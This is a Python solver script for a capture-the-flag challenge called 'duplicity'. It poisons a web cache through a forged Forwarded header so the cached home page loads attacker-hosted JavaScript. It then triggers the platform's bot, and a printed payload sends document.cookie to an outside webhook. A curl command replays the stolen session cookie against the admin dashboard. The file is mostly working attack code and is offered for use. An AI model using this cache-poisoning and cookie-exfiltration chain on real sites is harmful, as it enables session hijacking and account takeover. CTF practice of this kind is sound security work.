"""
Solver for `duplicity` -- web cache poisoning -> XSS -> opaque-cookie theft.

Flow:
  1. Wait for `/` to be cold (X-Cache: MISS) to guarantee the Forwarded
     header will actually be read by the origin.
  2. Poison `GET /` with Forwarded: host=<your-exfil-host>.
  3. Verify the HIT serves your injected <script src=//...>.
  4. Submit the instance's own URL to /submit -> triggers the platform bot.
  5. Bot visits, XSS runs in instance origin, exfil a sha256(FLAG) cookie
     to your webhook.
  6. Replay: curl -H 'Cookie: session=<hash>' https://instance/admin/dashboard

Usage:
  python3 solve.py https://duplicity-<id>.ctf <your-exfil-host> <your-webhook>
"""

import sys
import time
import requests

TTL_WAIT = 125   # > cache_proxy TTL_SECONDS (120)

# CORS-safe exfil: <img> fires regardless of cross-origin policy, and the
# ?c=... query hits the webhook's access log even if the response is a 404.
PAYLOAD_JS_TEMPLATE = """
new Image().src = "{webhook}?c=" + encodeURIComponent(document.cookie);
""".strip()


def wait_cold(base, tries=3):
    for i in range(tries):
        r = requests.get(base + "/")
        xc = r.headers.get("X-Cache")
        print(f"[*] cold-check {i+1}: X-Cache={xc}")
        if xc == "MISS":
            return
        print(f"[*] / is warm; waiting {TTL_WAIT}s for TTL ...")
        time.sleep(TTL_WAIT)
    raise SystemExit("could not get a cold / after retries")


def main(base, exfil_host, webhook):
    # 1. desync probe (different cache key, always safe)
    r = requests.get(base + "/", params=[("lang", "en"), ("lang", "fr")])
    print("[*] desync probe:", r.status_code, "X-Cache:", r.headers.get("X-Cache"))

    # 2. host PAYLOAD_JS_TEMPLATE at https://<exfil_host>/static/app.js
    print(f"[*] host this JS at https://{exfil_host}/static/app.js :\n")
    print(PAYLOAD_JS_TEMPLATE.format(webhook=webhook))

    # 3. wait for cold /, then poison
    wait_cold(base)
    r = requests.get(base + "/", headers={"Forwarded": f"host={exfil_host}"})
    print("\n[*] poison: X-Cache=", r.headers.get("X-Cache"))
    if r.headers.get("X-Cache") != "MISS":
        raise SystemExit("poison was not MISS -- / warmed between check and poison")
    assert exfil_host in r.text, "origin ignored Forwarded"

    # 4. verify the poisoned HIT
    r2 = requests.get(base + "/")
    assert r2.headers.get("X-Cache") == "HIT" and exfil_host in r2.text
    print("[+] poison confirmed: HIT serves //%s/static/app.js" % exfil_host)

    # 5. submit instance URL to bot
    sub = requests.post(base + "/submit", data={"url": base + "/"})
    print("[*] submit ->", sub.status_code, sub.text.strip())

    # 6. instructions for the replay leg
    print("""
[*] bot visit is queued. when your webhook receives the exfil, replay:
      curl -s -H 'Cookie: session=<sha256-from-webhook>' {base}/admin/dashboard
""".format(base=base))


if __name__ == "__main__":
    if len(sys.argv) != 4:
        sys.exit("usage: solve.py <base-url> <exfil-host> <webhook-url>")
    main(sys.argv[1].rstrip("/"), sys.argv[2], sys.argv[3])
